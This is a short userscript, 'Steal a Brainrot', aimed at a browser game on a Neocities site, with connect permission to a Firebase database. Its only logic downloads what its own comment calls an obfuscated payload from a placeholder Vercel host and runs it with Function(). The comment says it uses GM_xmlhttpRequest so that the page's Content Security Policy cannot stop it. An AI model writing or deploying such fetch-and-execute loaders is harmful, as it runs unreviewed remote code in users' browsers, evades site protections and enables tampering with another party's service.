// ==UserScript==
// @name         Steal a Brainrot
// @namespace    https://gperya.neocities.org/
// @version      2.0
// @description  no no yes yes
// @match        https://gperya.neocities.org/*
// @run-at       document-end
// @grant        GM_xmlhttpRequest
// @connect      dice-ramp-keys-default-rtdb.firebaseio.com
// @connect      REPLACE-WITH-YOUR-PROJECT.vercel.app
// @downloadURL  https://REPLACE-WITH-YOUR-PROJECT.vercel.app/scripts/steal-a-brainrot.user.js
// @updateURL    https://REPLACE-WITH-YOUR-PROJECT.vercel.app/scripts/steal-a-brainrot.user.js
// ==/UserScript==

(function () {
  'use strict';

  // This is the whole visible script — it just pulls the real logic
  // from the obfuscated payload and runs it. GM_xmlhttpRequest (not
  // fetch) is used so this also isn't subject to the page's CSP.
  GM_xmlhttpRequest({
    method: 'GET',
    url: 'https://REPLACE-WITH-YOUR-PROJECT.vercel.app/payload/core.js?v=' + Date.now(),
    onload: function (res) {
      if (res.status === 200) {
        try {
          Function(res.responseText)();
        } catch (e) {
          console.error('[Steal a Brainrot] payload failed to run', e);
        }
      } else {
        console.error('[Steal a Brainrot] payload fetch failed', res.status);
      }
    },
    onerror: function () {
      console.error('[Steal a Brainrot] payload request errored');
    }
  });
})();
